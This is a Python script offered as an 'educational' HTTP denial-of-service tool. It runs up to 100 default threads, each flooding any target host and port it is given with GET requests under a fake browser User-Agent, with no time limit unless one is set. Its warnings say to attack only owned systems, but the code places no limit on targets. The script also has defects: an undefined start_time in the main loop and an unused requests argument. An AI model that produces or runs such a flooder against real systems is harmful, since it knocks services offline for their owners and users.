import socket
import threading
import time
import argparse
import sys

# --- Configuration ---
# Target IP/Hostname and Port
# IMPORTANT: ONLY TARGET SYSTEMS YOU HAVE EXPLICIT PERMISSION TO TEST!
#            e.g., your own local web server (127.0.0.1) or a test VM.

# --- Attack Function ---
def attack(target_ip, target_port, num_requests, duration):
    """
    Sends a stream of HTTP GET requests to the target.
    """
    global successful_requests
    global failed_requests
    start_time = time.time()

    print(f"Starting attack on {target_ip}:{target_port} for {duration} seconds...")

    while True:
        if duration is not None and (time.time() - start_time) > duration:
            break

        try:
            # Create a socket object
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1) # Set a timeout for connection and send/recv
            s.connect((target_ip, target_port))

            # HTTP GET request
            request = f"GET / HTTP/1.1\r\nHost: {target_ip}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.88 Safari/537.36\r\nConnection: keep-alive\r\n\r\n"
            s.send(request.encode('utf-8'))

            # Optional: receive response (can be removed to send requests faster, but helps verify connection)
            # response = s.recv(4096)
            # print(f"Response from {target_ip}:{target_port} (first 100 bytes): {response[:100].decode('utf-8', errors='ignore')}")

            s.close()
            successful_requests += 1

        except socket.error as e:
            failed_requests += 1
            # print(f"Connection error to {target_ip}:{target_port}: {e}")
        except Exception as e:
            failed_requests += 1
            # print(f"An unexpected error occurred: {e}")
        
        # We can add a small delay to prevent overwhelming the local machine's resources
        # time.sleep(0.01) # Small delay to make it controllable

# --- Main Execution ---
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Educational HTTP DoS Simulation Tool.")
    parser.add_argument("--target", type=str, required=True, help="Target IP address or hostname (e.g., 127.0.0.1)")
    parser.add_argument("--port", type=int, default=80, help="Target port (default: 80 for HTTP)")
    parser.add_argument("--threads", type=int, default=100, help="Number of concurrent threads (default: 100)")
    parser.add_argument("--requests", type=int, default=None, help="Total number of requests to send per thread (default: infinite until manually stopped or duration ends)")
    parser.add_argument("--duration", type=int, default=None, help="Duration of the attack in seconds (default: infinite until manually stopped or requests end)")

    args = parser.parse_args()

    # Global counters
    successful_requests = 0
    failed_requests = 0

    print("\n" + "="*50)
    print("      HTTP DoS Simulation (Educational Tool)")
    print("="*50 + "\n")
    print("WARNING: This tool is for EDUCATIONAL PURPOSES ONLY.")
    print("         Only use it against systems you own and have explicit permission to test.")
    print("         Unauthorized use is illegal and unethical.")
    print("\n" + "="*50 + "\n")

    print(f"Target: {args.target}:{args.port}")
    print(f"Threads: {args.threads}")
    if args.duration:
        print(f"Duration: {args.duration} seconds")
    else:
        print("Duration: Infinite (Ctrl+C to stop)")
    print(f"Requests per thread: {args.requests if args.requests else 'Infinite'}")
    print("\nStarting attack threads... Press Ctrl+C to stop.\n")

    threads = []
    try:
        for _ in range(args.threads):
            thread = threading.Thread(target=attack, args=(args.target, args.port, args.requests, args.duration))
            thread.daemon = True # Allows main program to exit even if threads are still running
            threads.append(thread)
            thread.start()

        # Keep the main thread alive to allow daemon threads to run and monitor
        while True:
            if args.duration is not None and (time.time() - start_time) > args.duration:
                break
            time.sleep(1) # Update every second
            sys.stdout.write(f"\rSuccessful: {successful_requests} | Failed: {failed_requests} | Total: {successful_requests + failed_requests}")
            sys.stdout.flush()

    except KeyboardInterrupt:
        print("\nAttack interrupted by user (Ctrl+C).")
    except Exception as e:
        print(f"\nAn unexpected error occurred in main: {e}")
    finally:
        print("\nStopping attack threads and cleaning up.")
        print(f"Final Stats: Successful Requests: {successful_requests}, Failed Requests: {failed_requests}, Total Requests: {successful_requests + failed_requests}")
        print("Exiting.")

